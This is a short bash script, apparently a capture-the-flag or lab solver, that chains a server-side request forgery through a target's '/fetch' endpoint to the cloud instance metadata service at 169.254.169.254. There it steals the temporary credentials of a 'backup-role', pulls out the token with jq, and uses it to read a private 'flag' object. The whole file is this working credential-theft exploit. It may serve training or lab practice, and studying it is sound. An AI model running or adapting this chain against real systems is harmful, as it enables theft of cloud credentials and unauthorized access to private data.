#!/usr/bin/env bash
# IMDS family: SSRF -> IMDS -> assume-role -> read private object.
set -euo pipefail
site="${1:?Usage: $0 http://host:port}"; site="${site%/}"
meta='http://169.254.169.254/latest/meta-data/iam/security-credentials/backup-role'
role=$(curl -fsS --get --data-urlencode "url=$meta" "$site/fetch")
token=$(jq -er '.Token' <<< "$role")
curl -fsS -H "X-Role-Token: $token" "$site/objects/flag" | jq .
